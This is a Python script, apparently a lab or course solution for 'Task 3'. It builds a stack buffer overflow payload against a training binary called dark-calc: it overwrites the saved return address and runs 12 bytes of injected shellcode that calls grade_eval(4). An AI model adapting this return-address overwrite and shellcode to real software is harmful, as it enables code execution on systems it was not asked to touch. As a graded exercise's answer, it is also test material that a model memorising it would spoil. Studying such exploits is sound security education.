#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc (stack code execution).

dark-calc maps a fixed RWX stack at 0x721000000000, so both the shellcode
address and the saved return address are known.  input()'s buffer lives at
0x721000800fd0; the return address is at +0x18, and the shellcode goes right
after it at 0x721000800ff0 (12 bytes, just below the guard page).
"""
import struct
import sys

BUF = 0x721000800FD0
RET_SLOT = BUF + 0x18          # 16-byte buffer + 8-byte saved rbp
SHELLCODE = BUF + 0x20         # 0x721000800ff0
GRADE_EVAL = 0x401A87          # void grade_eval(int grade)


def p64(x):
    return struct.pack("<Q", x)


sc = b""
sc += b"\xbf\x04\x00\x00\x00"                  # mov edi, 4
sc += b"\xb8" + struct.pack("<I", GRADE_EVAL)  # mov eax, 0x401a87
sc += b"\xff\xd0"                              # call rax

payload = b"A" * 0x10 + b"A" * 0x8
payload += p64(SHELLCODE)
payload += sc

sys.stdout.buffer.write(payload)
